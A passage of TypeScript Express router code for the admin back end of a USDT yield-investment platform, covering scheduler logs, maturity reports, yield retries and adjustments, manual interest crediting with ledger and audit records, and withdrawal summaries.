    return sendSuccess(res, overview);
  }),
);

router.get(
  '/admin/yield/scheduler-logs',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const rawQuery = req.query as Record<string, unknown>;
    const pq = parsePaginationQuery(rawQuery, {
      defaultLimit: 10,
      defaultSortBy: 'startedAt',
      allowedSortFields: ['startedAt', 'completedAt', 'settledCount', 'failedCount', 'status'],
    });
    const where: Prisma.YieldJobRunWhereInput = {};
    if (pq.status) where.status = pq.status;
    const triggerFilter = String(rawQuery.triggerType || '')
      .trim()
      .toUpperCase();
    if (triggerFilter) where.triggerType = triggerFilter;
    const dateRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (dateRange) where.startedAt = dateRange;
    if (pq.q) {
      where.OR = [{ runUid: { contains: pq.q } }, { triggerType: { contains: pq.q } }];
    }

    const total = await prisma.yieldJobRun.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const items = await prisma.yieldJobRun.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
    });

    const triggerUserIds = Array.from(
      new Set(items.map((r) => r.triggeredById).filter((x): x is string => Boolean(x))),
    );
    const triggerUsers =
      triggerUserIds.length > 0
        ? await prisma.user.findMany({
            where: { id: { in: triggerUserIds } },
            select: { id: true, publicUid: true, name: true },
          })
        : [];
    const userById = new Map(triggerUsers.map((u) => [u.id, u]));

    const sanitizeLogText = (raw: string | null) =>
      raw
        ? raw
            .replace(/mysql:\/\/[^\s]+/gi, '[REDACTED_DSN]')
            .replace(/Bearer\s+[A-Za-z0-9._-]+/gi, 'Bearer [REDACTED]')
        : null;

    const mappedItems = items.map((r) => {
      const skippedCount = Math.max(0, r.processedCount - r.settledCount - r.failedCount);
      const durationMs =
        r.completedAt && r.startedAt
          ? Math.max(0, r.completedAt.getTime() - r.startedAt.getTime())
          : null;
      const actor = r.triggeredById ? userById.get(r.triggeredById) : null;
      return {
        ...r,
        skippedCount,
        durationMs,
        executionMode: r.triggerType === 'MANUAL_ADMIN_RUN' ? 'Manual' : 'Automatic',
        triggeredByName: actor ? `${actor.name} (${actor.publicUid})` : 'System Scheduler',
        errorSummary: sanitizeLogText(r.errorSummary),
        totalYieldDistributed: r.totalYieldDistributed.toFixed(2),
      };
    });

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Automated Yield Scheduler Execution Logs',
        subtitle: 'UTC Yield Engine Sweeps, Settled Totals & Diagnostic Audit',
        reportType: 'ADMIN_YIELD_LOGS',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel:
          pq.exportScope === 'all'
            ? `All Filtered Runs (${mappedItems.length} of ${total})`
            : `Current Page ${pagination.page} (${mappedItems.length} rows)`,
        appliedFilters: [
          ...(pq.status ? [`Status=${pq.status}`] : []),
          ...(triggerFilter ? [`Trigger=${triggerFilter}`] : []),
          ...(pq.q ? [`Search="${pq.q}"`] : []),
        ],
        totalMatchedRecords: total,
        rows: mappedItems,
        filenamePrefix: 'navrix-yield-scheduler-logs',
        columns: [
          { header: 'Run UID', width: 95, value: (r) => r.runUid },
          { header: 'Trigger', width: 95, value: (r) => `${r.executionMode} (${r.triggerType})` },
          { header: 'Status', width: 70, value: (r) => r.status },
          {
            header: 'Processed / OK / Fail',
            width: 90,
            value: (r) => `${r.processedCount} / ${r.settledCount} / ${r.failedCount}`,
          },
          {
            header: 'Distributed',
            width: 85,
            align: 'right',
            value: (r) => `${formatPdfAmount(r.totalYieldDistributed, 'USDT')}`,
          },
          { header: 'Started At', width: 105, value: (r) => formatPdfTimestampUtc(r.startedAt) },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-yield-scheduler-logs');
    }

    return sendSuccess(
      res,
      {
        items: mappedItems,
        total,
        page: pagination.page,
        limit: pagination.limit,
        pagination,
      },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/yield/maturities',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const rawQuery = req.query as Record<string, unknown>;
    const pq = parsePaginationQuery(rawQuery, {
      defaultLimit: 10,
      defaultSortBy: 'maturityDate',
      allowedSortFields: ['maturityDate', 'principalAmount', 'status', 'createdAt'],
    });
    const now = new Date();
    const endOfToday = new Date(now);
    endOfToday.setUTCHours(23, 59, 59, 999);
    const windowParam = String(rawQuery.window || 'all')
      .trim()
      .toLowerCase();
    const statusParam = String(rawQuery.status || '')
      .trim()
      .toUpperCase();

    const where: Prisma.InvestmentWhereInput = {};
    if (statusParam === 'COMPLETED') {
      where.status = InvestmentStatus.COMPLETED;
    } else if (statusParam === 'PENDING') {
      where.OR = [
        { status: InvestmentStatus.MATURED, principalReleasedAt: null },
        { status: InvestmentStatus.ACTIVE, maturityDate: { lte: now } },
      ];
    } else {
      where.status = {
        in: [InvestmentStatus.ACTIVE, InvestmentStatus.MATURED, InvestmentStatus.COMPLETED],
      };
    }

    if (windowParam === 'today') {
      where.maturityDate = { gte: new Date(now.setUTCHours(0, 0, 0, 0)), lte: endOfToday };
    } else if (windowParam === '7d') {
      where.maturityDate = { lte: new Date(Date.now() + 7 * 86_400_000) };
    } else if (windowParam === '30d') {
      where.maturityDate = { lte: new Date(Date.now() + 30 * 86_400_000) };
    }

    if (pq.q) {
      where.AND = [
        {
          OR: [
            { investmentUid: { contains: pq.q } },
            { user: { is: { name: { contains: pq.q } } } },
            { user: { is: { publicUid: { contains: pq.q } } } },
            { user: { is: { email: { contains: pq.q } } } },
            { plan: { is: { name: { contains: pq.q } } } },
          ],
        },
      ];
    }

    const [total, depositSum, withdrawalSum] = await Promise.all([
      prisma.investment.count({ where }),
      prisma.deposit.aggregate({
        where: { status: 'APPROVED' },
        _sum: { verifiedAmount: true, requestedAmount: true },
      }),
      prisma.withdrawal.aggregate({ where: { status: 'COMPLETED' }, _sum: { amount: true } }),
    ]);

    const availableTreasury = Prisma.Decimal.max(
      new Prisma.Decimal(0),
      new Prisma.Decimal(
        depositSum._sum.verifiedAmount || depositSum._sum.requestedAmount || 0,
      ).minus(new Prisma.Decimal(withdrawalSum._sum.amount || 0)),
    );

    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
      pq.isPdfExport && pq.exportScope === 'all' ? 0 : (pagination.page - 1) * pagination.limit;

    const rows = await prisma.investment.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip,
      take,
      include: {
        user: { select: { publicUid: true, name: true, email: true } },
        plan: { select: { code: true, name: true, durationDays: true, totalReturnRate: true } },
      },
    });

    const mapped = rows.map((inv) => {
      const principalDec = new Prisma.Decimal(inv.principalAmount || 0);
      const settledDec = new Prisma.Decimal(inv.accruedYieldNet || inv.interestAmount || 0);
      const expDec =
        Number(inv.expectedTotalReturn || 0) > 0
          ? new Prisma.Decimal(inv.expectedTotalReturn)
          : principalDec
              .mul(new Prisma.Decimal(inv.totalReturnRate || inv.interestRate || 0))
              .div(100);
      const remainingYieldDec = Prisma.Decimal.max(new Prisma.Decimal(0), expDec.minus(settledDec));
      const remDays = inv.maturityDate
        ? Math.max(0, Math.ceil((new Date(inv.maturityDate).getTime() - Date.now()) / 86_400_000))
        : 0;
      const settlementStatus = inv.principalReleasedAt
        ? 'SETTLED'
        : inv.status === InvestmentStatus.MATURED ||
            (inv.maturityDate && new Date(inv.maturityDate) <= new Date())
          ? 'SETTLEMENT_PENDING'
          : 'UPCOMING';

      return {
        investmentUid: inv.investmentUid,
        investorName: inv.user.name,
        investorUid: inv.user.publicUid,
        investorEmail: inv.user.email,
        planCode: inv.plan?.code || null,
        planName: inv.plan?.name || 'Investment Plan',
        principalAmount: principalDec.toFixed(2),
        settledEarnings: settledDec.toFixed(2),
        remainingScheduledEarnings: remainingYieldDec.toFixed(2),
        maturityDate: inv.maturityDate,
        remainingDays: remDays,
        fundingAvailableUsdt: availableTreasury.toFixed(2),
        hasSufficientFunding: availableTreasury.gte(principalDec),
        status: inv.status,
        settlementStatus,
        settlementReference: inv.principalReleaseLedgerId || null,
        principalReleasedAt: inv.principalReleasedAt,
      };
    });

    if (pq.isPdfExport) {
      const pdf = await generateNavrixPdfBuffer({
        title: 'Admin Maturity & Principal Settlement Report',
        subtitle: 'Upcoming Maturities, Funding Coverage & Settlement References',
        reportType: 'ADMIN_MATURITIES',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel: `Page ${pagination.page} (${mapped.length} of ${total})`,
        appliedFilters: [
          ...(windowParam !== 'all' ? [`Window=${windowParam}`] : []),
          ...(statusParam ? [`Status=${statusParam}`] : []),
        ],
        totalMatchedRecords: total,
        rows: mapped,
        filenamePrefix: 'navrix-admin-maturities',
        columns: [
          { header: 'Investment ID', width: 95, value: (r) => r.investmentUid },
          { header: 'Investor', width: 110, value: (r) => `${r.investorName} (${r.investorUid})` },
          {
            header: 'Principal',
            width: 80,
            align: 'right',
            value: (r) => formatPdfAmount(r.principalAmount, 'USDT'),
          },
          {
            header: 'Settled Yield',
            width: 80,
            align: 'right',
            value: (r) => formatPdfAmount(r.settledEarnings, 'USDT'),
          },
          { header: 'Maturity', width: 95, value: (r) => formatPdfTimestampUtc(r.maturityDate) },
          { header: 'Settlement', width: 95, value: (r) => r.settlementStatus },
        ],
      });
      return sendPdfResponse(res, pdf, 'navrix-admin-maturities');
    }

    return sendSuccess(
      res,
      { items: mapped, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.get(
  '/admin/yield/pending-failed',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'scheduledDate',
      allowedSortFields: ['scheduledDate', 'dayNumber', 'scheduledAmount', 'status'],
    });
    const now = new Date();
    const filterStatus = String(req.query.status || '')
      .trim()
      .toUpperCase();
    const where: Prisma.InvestmentDailyScheduleWhereInput =
      filterStatus === 'FAILED'
        ? { status: 'FAILED' }
        : filterStatus === 'DUE'
          ? { status: 'PENDING', scheduledDate: { lte: now } }
          : filterStatus === 'PENDING'
            ? { status: 'PENDING' }
            : {
                OR: [{ status: 'FAILED' }, { status: 'PENDING', scheduledDate: { lte: now } }],
              };
    if (pq.q) {
      where.investment = {
        is: {
          OR: [
            { investmentUid: { contains: pq.q } },
            { user: { is: { name: { contains: pq.q } } } },
            { user: { is: { email: { contains: pq.q } } } },
          ],
        },
      };
    }

    const total = await prisma.investmentDailySchedule.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const items = await prisma.investmentDailySchedule.findMany({
      where,
      orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
      skip: (pagination.page - 1) * pagination.limit,
      take: pagination.limit,
      include: {
        investment: {
          select: {
            investmentUid: true,
            principalAmount: true,
            status: true,
            user: { select: { publicUid: true, name: true, email: true } },
            plan: { select: { code: true, name: true } },
          },
        },
      },
    });

    return sendSuccess(
      res,
      { items, total, page: pagination.page, limit: pagination.limit, pagination },
      200,
      pagination,
    );
  }),
);

router.post(
  '/admin/yield/run-now',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const cb = getYieldEngineCallbacks();
    const summary = await runAutomatedYieldSweep(prisma, cb, {
      triggerType: 'MANUAL_ADMIN_RUN',
      triggeredById: req.userId!,
      processMaturities: () => processDueInvestmentMaturities(),
    });
    const skippedCount = Math.max(
      0,
      summary.processedCount - summary.settledCount - summary.failedCount,
    );
    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.YIELD_SCHEDULER_RUN,
      targetType: 'YIELD_SCHEDULER',
      targetId: summary.runUid || 'YIELD_SWEEP',
      newValue: { ...summary, skippedCount },
      ...meta,
    });
    return sendSuccess(res, { ...summary, skippedCount });
  }),
);

router.post(
  '/admin/yield/backfill-schedules',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const cb = getYieldEngineCallbacks();
    const resBackfill = await backfillAndNormalizeYieldSchedules(prisma, cb);
    return sendSuccess(res, resBackfill);
  }),
);

router.post(
  '/admin/yield/reconcile-migration',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const dryRun = req.body?.dryRun !== false;
    const cb = getYieldEngineCallbacks();
    const report = await migrateAndReconcileInvestments(prisma, cb, {
      dryRun,
      adminId: req.userId!,
      actorRole: req.user.role,
      meta: getRequestMeta(req),
    });
    return sendSuccess(res, report);
  }),
);

router.post(
  '/admin/yield/schedules/:id/retry',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const scheduleId = String(req.params.id);
    const existing = await prisma.investmentDailySchedule.findUnique({
      where: { id: scheduleId },
      include: { investment: { select: { investmentUid: true, yieldSchedule: true } } },
    });
    if (!existing) {
      return sendError(res, 'SCHEDULE_NOT_FOUND', 'Daily schedule entry not found.', 404);
    }
    const tz = getConfiguredBusinessTimezone();
    const mode = normalizeYieldScheduleMode(existing.investment?.yieldSchedule);
    if (
      mode === 'WEEKDAYS_ONLY' &&
      (isWeekendDateInTimezone(new Date(), tz) ||
        isWeekendDateInTimezone(existing.scheduledDate, tz))
    ) {
      return sendError(
        res,
        'WEEKEND_YIELD_EXCLUDED',
        'Yield credits for Monday–Friday plans are paused on Saturdays and Sundays and resume automatically on Monday.',
        409,
      );
    }
    const cb = getYieldEngineCallbacks();
    const result = await settleScheduleItemInternal(prisma, scheduleId, cb);
    const meta = getRequestMeta(req);
    await recordAudit({
      adminId: req.userId,
      actorRole: req.user.role,
      action: AuditAction.YIELD_SCHEDULER_RUN,
      targetType: 'YIELD_SCHEDULE',
      targetId: result.investmentUid || scheduleId,
      newValue: {
        scheduleId,
        settled: result.settled,
        alreadySettled: Boolean(result.alreadySettled),
        amount: result.amount.toFixed(2),
      },
      ...meta,
    });
    return sendSuccess(res, {
      settled: result.settled,
      alreadySettled: Boolean(result.alreadySettled),
      amount: result.amount.toFixed(2),
      investmentUid: result.investmentUid || null,
    });
  }),
);

router.get(
  '/admin/investments/:id/schedule',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const rawQuery = req.query as Record<string, unknown>;
    const detail = await buildCompleteInvestmentScheduleView(prisma, uidOrId, {
      status: rawQuery.status ? String(rawQuery.status) : undefined,
      dateFrom: rawQuery.dateFrom ? String(rawQuery.dateFrom) : undefined,
      dateTo: rawQuery.dateTo ? String(rawQuery.dateTo) : undefined,
    });
    if (!detail) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment not found.', 404);
    }

    if (String(rawQuery.export || '').toLowerCase() === 'pdf') {
      const pdf = await generateNavrixPdfBuffer({
        title: `Complete Yield Schedule — ${detail.investmentUid}`,
        subtitle: `${detail.overview.planName} · ${detail.overview.durationDays} Days · ${detail.overview.totalReturnRate}% Target`,
        reportType: 'INVESTMENT_SCHEDULE',
        generatedBy: `${req.user.name} (${req.user.publicUid})`,
        scopeLabel: `${detail.user.name} (${detail.user.publicUid}) · ${detail.completeSchedule.length} entries`,
        appliedFilters: rawQuery.status ? [`Status=${String(rawQuery.status)}`] : [],
        totalMatchedRecords: detail.completeSchedule.length,
        rows: detail.completeSchedule,
        filenamePrefix: `navrix-schedule-${detail.investmentUid}`,
        columns: [
          {
            header: 'Cal / Elig Day',
            width: 65,
            value: (r) => `D${r.calendarDayNumber ?? '—'} / E${r.eligibleDayNumber ?? '—'}`,
          },
          {
            header: 'Date & Weekday',
            width: 95,
            value: (r) => `${r.scheduledDate.slice(0, 10)} (${r.dayOfWeek.slice(0, 3)})`,
          },
          {
            header: 'Scheduled',
            width: 70,
            align: 'right',
            value: (r) => formatPdfAmount(r.scheduledYieldAmount, 'USDT'),
          },
          {
            header: 'Credited',
            width: 70,
            align: 'right',
            value: (r) => formatPdfAmount(r.actualCreditedAmount, 'USDT'),
          },
          {
            header: 'Cumulative',
            width: 75,
            align: 'right',
            value: (r) => formatPdfAmount(r.cumulativeSettledEarnings, 'USDT'),
          },
          { header: 'Status', width: 75, value: (r) => r.status },
          { header: 'Ref / Notes', width: 95, value: (r) => r.ledgerRef || r.notes || '—' },
        ],
      });
      return sendPdfResponse(res, pdf, `navrix-schedule-${detail.investmentUid}`);
    }

    return sendSuccess(res, detail);
  }),
);

router.post(
  '/admin/investments/:id/adjust',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const direction =
      String(req.body?.direction || 'CREDIT')
        .trim()
        .toUpperCase() === 'DEBIT'
        ? 'DEBIT'
        : 'CREDIT';
    const amountUsdt = Number(req.body?.amount);
    const periodKey = String(req.body?.periodKey || `ADJ-${Date.now()}`)
      .trim()
      .toUpperCase();
    const reason = String(req.body?.reason || '').trim();

    if (!Number.isFinite(amountUsdt) || amountUsdt <= 0) {
      return sendError(
        res,
        'VALIDATION_ERROR',
        'Adjustment amount must be greater than zero.',
        400,
      );
    }
    if (reason.length < 10) {
      return sendError(
        res,
        'ADJUSTMENT_REASON_REQUIRED',
        'A clear audit reason (minimum 10 characters) is mandatory for manual yield adjustments.',
        400,
      );
    }

    const cb = getYieldEngineCallbacks();
    try {
      const result = await applyManualYieldCorrectionInternal(prisma, cb, {
        investmentUidOrId: uidOrId,
        direction,
        amountUsdt,
        periodKey,
        reason,
        adminId: req.userId!,
        actorRole: req.user.role,
        meta: getRequestMeta(req),
      });
      return sendSuccess(res, result, 201);
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Unable to apply adjustment.';
      if (msg === 'INVESTMENT_NOT_FOUND') {
        return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment not found.', 404);
      }
      if (msg.includes('already exists')) {
        return sendError(res, 'DUPLICATE_ADJUSTMENT_PERIOD', msg, 409);
      }
      return sendError(res, 'ADJUSTMENT_FAILED', msg, 400);
    }
  }),
);

router.post(
  '/admin/investments/:id/interest',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const uidOrId = String(req.params.id);
    const calculationModel = String(
      req.body?.calculationModel || 'PERCENTAGE',
    ) as InterestCalculationModel;
    const rateOrAmount = Number(req.body?.rateOrAmount);
    const periodKey = String(req.body?.periodKey || '')
      .trim()
      .toUpperCase();
    const description = req.body?.description ? String(req.body.description).trim() : undefined;
    const allowPolicyOverride =
      Boolean(req.body?.allowPolicyOverride) && isMasterAdminRole(req.user.role);
    const overrideReason = req.body?.overrideReason ? String(req.body.overrideReason).trim() : '';

    if (!periodKey || !Number.isFinite(rateOrAmount) || rateOrAmount <= 0) {
      return sendError(
        res,
        'VALIDATION_ERROR',
        'Valid period key and positive rate/amount are required.',
        400,
      );
    }

    const inv = await prisma.investment.findFirst({
      where: { OR: [{ investmentUid: uidOrId }, { id: uidOrId }] },
      include: { plan: true, user: { select: { email: true, name: true } } },
    });
    if (!inv) {
      return sendError(res, 'INVESTMENT_NOT_FOUND', 'Investment not found.', 404);
    }
    if (inv.status !== InvestmentStatus.ACTIVE) {
      return sendError(
        res,
        'INVESTMENT_NOT_ACTIVE',
        'Interest can only be credited to ACTIVE investments.',
        409,
      );
    }

    const dup = await prisma.interestRecord.findUnique({
      where: { investmentId_periodKey: { investmentId: inv.id, periodKey } },
    });
    if (dup) {
      return sendError(
        res,
        'DUPLICATE_INTEREST_PERIOD',
        `Interest for period "${periodKey}" has already been credited.`,
        409,
      );
    }

    const rateOrAmountDec = new Prisma.Decimal(rateOrAmount.toFixed(8));
    let calculatedInterest =
      calculationModel === InterestCalculationModel.FIXED_AMOUNT
        ? rateOrAmountDec
        : inv.principalAmount.mul(rateOrAmountDec).div(100);
    calculatedInterest = new Prisma.Decimal(calculatedInterest.toFixed(8));

    if (calculatedInterest.lte(0)) {
      return sendError(
        res,
        'VALIDATION_ERROR',
        'Calculated profit must be greater than zero.',
        400,
      );
    }

    const snap = (inv.termsSnapshot || {}) as Record<string, unknown>;
    const capRateRaw = snap.maxCumulativeYieldRate ?? inv.plan?.maxCumulativeYieldRate;
    if (capRateRaw !== null && capRateRaw !== undefined && Number(capRateRaw) > 0) {
      const capDec = new Prisma.Decimal(Number(capRateRaw).toFixed(4));
      const maxTotalYield = inv.principalAmount.mul(capDec).div(100);
      const projectedTotalYield = inv.interestAmount.plus(calculatedInterest);
      if (projectedTotalYield.gt(maxTotalYield)) {
        if (!allowPolicyOverride) {
          return sendError(
            res,
            'CUMULATIVE_YIELD_CAP_EXCEEDED',
            `Crediting +${calculatedInterest.toFixed(2)} USDT pushes cumulative yield (${projectedTotalYield.toFixed(2)} USDT) past the plan cap of ${capDec.toFixed(2)}% (${maxTotalYield.toFixed(2)} USDT).`,
            422,
            {
              existingYield: inv.interestAmount.toFixed(2),
              calculatedInterest: calculatedInterest.toFixed(2),
              projectedTotalYield: projectedTotalYield.toFixed(2),
              maxCumulativeYieldRate: capDec.toFixed(2),
              maxAllowedAmount: maxTotalYield.toFixed(2),
            },
          );
        }
        if (overrideReason.length < 5) {
          return sendError(
            res,
            'OVERRIDE_REASON_REQUIRED',
            'Master Admin yield policy override requires a clear audit reason (min 5 characters).',
            400,
          );
        }
      }
    }

    const meta = getRequestMeta(req);
    let result: { interestRecord: any; ledgerEntry: any };
    try {
      result = await prisma.$transaction(async (tx) => {
        const wallet = await lockUserWallet(tx, inv.userId, 'USDT');
        const totalBefore = wallet.availableBalance
          .plus(wallet.lockedBalance)
          .plus(wallet.investedBalance);
        const totalAfter = totalBefore.plus(calculatedInterest);

        const ledgerUid = await nextReadableUid(tx, 'LED', true);
        const ledgerEntry = await tx.ledgerEntry.create({
          data: {
            ledgerUid,
            userId: inv.userId,
            walletId: wallet.id,
            transactionType: LedgerTransactionType.INTEREST,
            direction: LedgerDirection.CREDIT,
            asset: 'USDT',
            amount: calculatedInterest,
            balanceBefore: totalBefore,
            balanceAfter: totalAfter,
            referenceType: 'INVESTMENT',
            referenceId: inv.investmentUid,
            idempotencyKey: `interest:${inv.id}:${periodKey}`,
            description: description || `Interest credit (${periodKey}) for ${inv.investmentUid}`,
            createdById: req.userId!,
          },
        });

        await tx.wallet.update({
          where: { id: wallet.id },
          data: {
            availableBalance: wallet.availableBalance.plus(calculatedInterest),
            availableProfit: wallet.availableProfit.plus(calculatedInterest),
            version: { increment: 1 },
          },
        });

        const interestUid = await nextReadableUid(tx, 'INT', true);
        const interestRecord = await tx.interestRecord.create({
          data: {
            interestUid,
            investmentId: inv.id,
            userId: inv.userId,
            periodKey,
            calculationModel,
            rateApplied: new Prisma.Decimal(rateOrAmount.toFixed(4)),
            principalSnapshot: inv.principalAmount,
            amount: calculatedInterest,
            ledgerEntryId: ledgerEntry.id,
            status: 'CREDITED',
            description: description || null,
            createdById: req.userId!,
          },
        });

        await tx.investment.update({
          where: { id: inv.id },
          data: { interestAmount: inv.interestAmount.plus(calculatedInterest) },
        });

        await recordAudit(
          {
            adminId: req.userId,
            actorRole: req.user.role,
            action: AuditAction.INTEREST_CREATED,
            targetType: 'INVESTMENT',
            targetId: inv.investmentUid,
            newValue: {
              interestUid,
              periodKey,
              calculationModel,
              rateApplied: rateOrAmount,
              amount: calculatedInterest.toFixed(2),
              allowPolicyOverride,
              overrideReason: allowPolicyOverride ? overrideReason : undefined,
            },
            ...meta,
          },
          tx,
        );

        await notifyUser(
          {
            userId: inv.userId,
            eventType: NotificationEventType.INTEREST_CREDITED,
            title: 'Yield / Interest Credited',
            message: `+${calculatedInterest.toFixed(2)} USDT profit credited to your withdrawable profit balance for ${inv.investmentUid}.`,
            metadata: { investmentUid: inv.investmentUid, interestUid, periodKey },
          },
          tx,
        );

        return { interestRecord, ledgerEntry };
      });
    } catch (err) {
      if ((err as { code?: string })?.code === 'P2002') {
        return sendError(
          res,
          'DUPLICATE_INTEREST_PERIOD',
          `Interest for period "${periodKey}" has already been credited.`,
          409,
        );
      }
      throw err;
    }

    if (req.body?.sendEmail && inv.user?.email) {
      const baseUrl =
        process.env.WEB_URL || process.env.PUBLIC_WEB_URL || 'https://testing.navrix.net';
      const html = renderInstitutionalEmail({
        badge: 'Yield Credited',
        badgeColor: '#34d399',
        title: `+${calculatedInterest.toFixed(2)} USDT Yield Credited`,
        subtitle: `Vault Reference ${inv.investmentUid} · Period ${periodKey}`,
        greeting: `Hello ${inv.user.name || 'Investor'},`,
        introHtml: `An administration yield credit for period <strong>${escapeHtml(periodKey)}</strong> has been posted to your vault <strong>${escapeHtml(inv.investmentUid)}</strong> (${escapeHtml(inv.plan?.name || 'Investment Vault')}).`,
        rows: [
          { label: 'Vault Reference', value: inv.investmentUid, mono: true, accent: '#f5b82e' },
          { label: 'Principal Snapshot', value: `${inv.principalAmount.toFixed(2)} USDT` },
          {
            label: 'Credited Yield',
            value: `+${calculatedInterest.toFixed(2)} USDT`,
            accent: '#34d399',
          },
          { label: 'Period Key', value: periodKey, mono: true },
        ],
        ctaLabel: 'View Yield History',
        ctaUrl: `${baseUrl}/interest-history`,
        footerNote: 'Credited yield is tracked in your Available Profit balance.',
      });
      dispatchHtmlEmail({
        to: inv.user.email,
        subject: `[${BRAND_CONFIG.name}] +${calculatedInterest.toFixed(2)} USDT Yield Credited (${inv.investmentUid})`,
        html,
      }).catch(() => undefined);
    }

    invalidateUserPortfolioCache(inv.userId);
    return sendSuccess(res, result);
  }),
);

router.get(
  '/admin/withdrawals/summary',
  requireAuth,
  requireAdmin,
  asyncHandler(async (_req, res) => {
    const groups = await prisma.withdrawal.groupBy({
      by: ['status'],
      _count: { id: true },
      _sum: { amount: true, netAmount: true },
    });

    const summary = {
      pendingCount: 0,
      approvedCount: 0,
      processingCount: 0,
      paidCount: 0,
      rejectedCount: 0,
      failedCount: 0,
      totalCount: 0,
      pendingAmountUsdt: '0.00000000',
      approvedAmountUsdt: '0.00000000',
      processingAmountUsdt: '0.00000000',
      paidAmountUsdt: '0.00000000',
      rejectedAmountUsdt: '0.00000000',
      failedAmountUsdt: '0.00000000',
      totalAmountUsdt: '0.00000000',
      totalNetAmountUsdt: '0.00000000',
    };

    let totalGross = new Prisma.Decimal(0);
    let totalNet = new Prisma.Decimal(0);

    for (const g of groups) {
      const count = g._count.id;
      const netSum = g._sum.netAmount ?? new Prisma.Decimal(0);
      const grossSum = g._sum.amount ?? new Prisma.Decimal(0);
      summary.totalCount += count;
      totalGross = totalGross.plus(grossSum);
      totalNet = totalNet.plus(netSum);

      switch (g.status) {
        case WithdrawalStatus.PENDING_REVIEW:
          summary.pendingCount = count;
          summary.pendingAmountUsdt = netSum.toFixed(8);
          break;
        case WithdrawalStatus.APPROVED:
          summary.approvedCount = count;
          summary.approvedAmountUsdt = netSum.toFixed(8);
          break;
        case WithdrawalStatus.PROCESSING:
          summary.processingCount = count;
          summary.processingAmountUsdt = netSum.toFixed(8);
          break;
        case WithdrawalStatus.COMPLETED:
          summary.paidCount = count;
          summary.paidAmountUsdt = netSum.toFixed(8);
          break;
        case WithdrawalStatus.REJECTED:
          summary.rejectedCount = count;
          summary.rejectedAmountUsdt = netSum.toFixed(8);
          break;
        case WithdrawalStatus.FAILED:
          summary.failedCount = count;
          summary.failedAmountUsdt = netSum.toFixed(8);
          break;
      }
    }

    summary.totalAmountUsdt = totalGross.toFixed(8);
    summary.totalNetAmountUsdt = totalNet.toFixed(8);
    return sendSuccess(res, summary);
  }),
);

router.get(
  '/admin/withdrawals',
  requireAuth,
  requireAdmin,
  asyncHandler(async (req, res) => {
    const pq = parsePaginationQuery(req.query as Record<string, unknown>, {
      defaultLimit: 10,
      defaultSortBy: 'createdAt',
      allowedSortFields: ['createdAt', 'amount', 'netAmount', 'status', 'reviewedAt'],
    });
    const where: Prisma.WithdrawalWhereInput = {};
    if (pq.status && Object.values(WithdrawalStatus).includes(pq.status as WithdrawalStatus)) {
      where.status = pq.status as WithdrawalStatus;
    }
    const rawAdminSource = String((req.query as Record<string, unknown>)?.sourceBucket || '')
      .trim()
      .toUpperCase();
    if (['PROFIT', 'PRINCIPAL', 'AUTO'].includes(rawAdminSource)) {
      where.sourceBucket = rawAdminSource;
    }
    if (pq.q) {
      where.OR = [
        { withdrawalUid: { contains: pq.q } },
        { destinationAddress: { contains: pq.q } },
        { transactionHash: { contains: pq.q } },
        { user: { is: { publicUid: { contains: pq.q } } } },
        { user: { is: { name: { contains: pq.q } } } },
        { user: { is: { email: { contains: pq.q } } } },
      ];
    }
    const createdRange = buildDateRangeFilter(pq.dateFrom, pq.dateTo);
    if (createdRange) where.createdAt = createdRange;

    const includeObj = {
      user: {
        select: {
          publicUid: true,
          name: true,
          email: true,
          payoutWalletAddress: true,
          payoutWalletUpdatedAt: true,
        },
      },
      admin: { select: { publicUid: true, name: true } },
    };

    if (!pq.isPaginated && !pq.isPdfExport) {
      const items = await prisma.withdrawal.findMany({
        where,
        orderBy: buildDeterministicOrderBy(pq.sortBy, pq.sortOrder),
        include: includeObj,
      });
      return sendSuccess(
        res,
        items.map((item) => ({
          ...item,
          walletVerified: Boolean(
            item.user?.payoutWalletAddress &&
            item.user.payoutWalletAddress.toLowerCase() === item.destinationAddress.toLowerCase(),
          ),
        })),
      );
    }

    const total = await prisma.withdrawal.count({ where });
    const pagination = buildPaginationMeta(pq.page, pq.limit, total);
    const take =
      pq.isPdfExport && pq.exportScope === 'all' ? MAX_PDF_EXPORT_ROWS : pagination.limit;
    const skip =
